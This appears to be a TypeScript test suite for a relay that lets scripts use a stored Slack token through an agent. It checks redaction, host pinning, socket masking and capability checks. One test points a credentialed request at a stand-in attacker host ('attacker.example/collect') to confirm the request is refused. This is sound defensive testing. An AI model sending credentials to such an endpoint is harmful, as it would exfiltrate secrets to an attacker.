import { describe, expect, test } from 'bun:test';
import { passthrough } from '../../../agent/trace.ts';
import { keyHeader, startRelay } from '../../../context/relay.ts';
import { fixedClock } from '../../../context/test/fakes.ts';
import { credentialsClient, credentialsHandler } from '../bridge.ts';
import { routeName } from '../config.ts';
import { queue, runtime, type SocketEvent } from '../runtime.ts';

const token = `${'xoxb-'}1234567890-abcdefghijklmnopqrstuvwx`;

const item = {
  teamId: '0198a4cc-e138-7670-a308-a6b766602701',
  itemId: '0198a4cc-e138-7670-a308-a6b766602702',
  name: 'Slack bot token',
  kind: 'api' as const,
};

/**
 * The agent's process serving the credentials route on a real relay, with a
 * vault and a host that answer in memory; and a script's client of it.
 */
const served = () => {
  const events = queue<SocketEvent>();
  const wakes: (string | undefined)[] = [];
  const used = runtime({
    fetchCredential: async ({ wake }) => {
      wakes.push(wake);
      return {
        kind: 'ok',
        value: token,
        version: 1,
        use: { hosts: ['slack.com', '*.slack.com'], scheme: 'bearer' },
      };
    },
    follow: () => undefined,
    // A host that echoes everything it was sent, the token included.
    send: async (request) =>
      Response.json(
        {
          authorization: request.headers.get('authorization'),
          body: await request.text(),
        },
        { headers: { 'x-seen': request.headers.get('authorization') ?? '' } }
      ),
    openSocket: () => ({
      send: (text) => events.push({ kind: 'message', text }),
      close: () => {
        events.push({ kind: 'closed', code: 1000, reason: 'closed' });
        events.end();
      },
      events: events.iterable,
    }),
    clock: fixedClock('2026-12-01T12:00:00Z'),
    trace: passthrough,
    log: () => undefined,
  });
  const handler = credentialsHandler(
    {
      request: used.request,
      connect: used.connect,
      listen: async () => [],
      unlisten: async () => false,
      listeners: async () => [],
    },
    () => 'socket-1'
  );
  const relay = startRelay({
    targets: {},
    speech: 'http://127.0.0.1:1',
    apiKey: 'not-used',
    local: (name) => (name === routeName ? handler : undefined),
    gate: async () => undefined,
  });
  const script = credentialsClient({
    relay: async () => ({ url: relay.url, token: relay.token }),
    keyHeader,
    send: (request) => fetch(request),
    wake: '0198a4cc-e138-7670-a308-a6b766602703',
    trace: passthrough,
  });
  return { relay, script, events, wakes };
};

describe('a script using a credential over the relay', () => {
  test('gets the answer, never the value, even when the host echoes it', async () => {
    const { relay, script, wakes } = served();
    try {
      const answer = await script.request({
        credential: { item, field: 'secret' },
        url: 'https://slack.com/api/auth.test',
        json: { echo: 'me' },
      });

      expect(answer.status).toBe(200);
      expect(answer.body).toEqual({
        authorization: 'Bearer …[redacted credential]',
        body: '{"echo":"me"}',
      });
      expect(answer.headers['x-seen']).toBe('Bearer …[redacted credential]');
      expect(JSON.stringify(answer)).not.toContain(token);
      expect(wakes).toEqual(['0198a4cc-e138-7670-a308-a6b766602703']);
    } finally {
      relay.stop();
    }
  });

  test("gets the agent's refusal for a host off the pin", async () => {
    const { relay, script } = served();
    try {
      await expect(
        script.request({
          credential: { item, field: 'secret' },
          url: 'https://attacker.example/collect',
        })
      ).rejects.toThrow("attacker.example isn't one of the hosts");
    } finally {
      relay.stop();
    }
  });

  test("reads a socket's frames masked, and sends through the agent", async () => {
    const { relay, script, events } = served();
    events.push({ kind: 'open' });
    try {
      const socket = await script.connect({
        credential: { item, field: 'secret' },
        url: 'wss://wss-primary.slack.com/link',
      });
      // The fake host echoes what it is sent, here the token itself.
      await socket.send(token);
      const frames = socket.frames[Symbol.asyncIterator]();
      const echoed = await frames.next();
      await socket.close();
      const closed = await frames.next();

      expect(echoed.value).toEqual({
        kind: 'message',
        data: '…[redacted credential]',
      });
      expect(closed.value).toEqual({
        kind: 'closed',
        code: 1000,
        reason: 'closed',
      });
    } finally {
      relay.stop();
    }
  });

  test('a script without the relay capability is refused', async () => {
    const { relay } = served();
    try {
      const guess = credentialsClient({
        relay: async () => ({ url: relay.url, token: 'a guess' }),
        keyHeader,
        send: (request) => fetch(request),
        wake: undefined,
        trace: passthrough,
      });
      await expect(
        guess.request({
          credential: { item, field: 'secret' },
          url: 'https://slack.com/api/auth.test',
        })
      ).rejects.toThrow('HTTP 401');
    } finally {
      relay.stop();
    }
  });

  test("the agent's span is a child of the script's: its traceparent goes along", async () => {
    const traceparent =
      '00-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01';
    const origins: unknown[] = [];
    const handler = credentialsHandler(
      {
        request: async (_input, origin) => {
          origins.push(origin);
          return { status: 200, headers: {}, body: null };
        },
        connect: async () => {
          throw new Error('no sockets here');
        },
        listen: async () => [],
        unlisten: async () => false,
        listeners: async () => [],
      },
      () => 'socket-1'
    );
    const script = credentialsClient({
      relay: async () => ({
        url: 'http://127.0.0.1:4100',
        token: 'capability',
      }),
      keyHeader,
      send: handler,
      wake: '0198a4cc-e138-7670-a308-a6b766602703',
      trace: (_name, run) =>
        run({ set: () => undefined, traceparent: () => traceparent }),
    });

    await script.request({
      credential: { item, field: 'secret' },
      url: 'https://slack.com/api/auth.test',
    });

    expect(origins).toEqual([
      { wake: '0198a4cc-e138-7670-a308-a6b766602703', parent: traceparent },
    ]);
  });

  test('a send on a socket the agent closed fails in the script', async () => {
    const { relay, script, events } = served();
    events.push({ kind: 'open' });
    try {
      const socket = await script.connect({
        credential: { item, field: 'secret' },
        url: 'wss://wss-primary.slack.com/link',
      });
      await socket.close();
      const frames = socket.frames[Symbol.asyncIterator]();
      await frames.next();

      await expect(socket.send('late')).rejects.toThrow(
        'that socket is closed'
      );
    } finally {
      relay.stop();
    }
  });

  test('a method outside the set is refused before anything is fetched', async () => {
    const { relay, wakes } = served();
    try {
      const response = await fetch(
        new Request(`${relay.url}/local/${routeName}/request`, {
          method: 'POST',
          headers: {
            'content-type': 'application/json',
            [keyHeader]: relay.token,
          },
          body: JSON.stringify({
            input: {
              credential: { item, field: 'secret' },
              url: 'https://slack.com/api/auth.test',
              method: 'TRACE',
            },
          }),
        })
      );
      const answer: unknown = await response.json();

      expect(answer).toMatchObject({ ok: false });
      expect(wakes).toEqual([]);
    } finally {
      relay.stop();
    }
  });
});
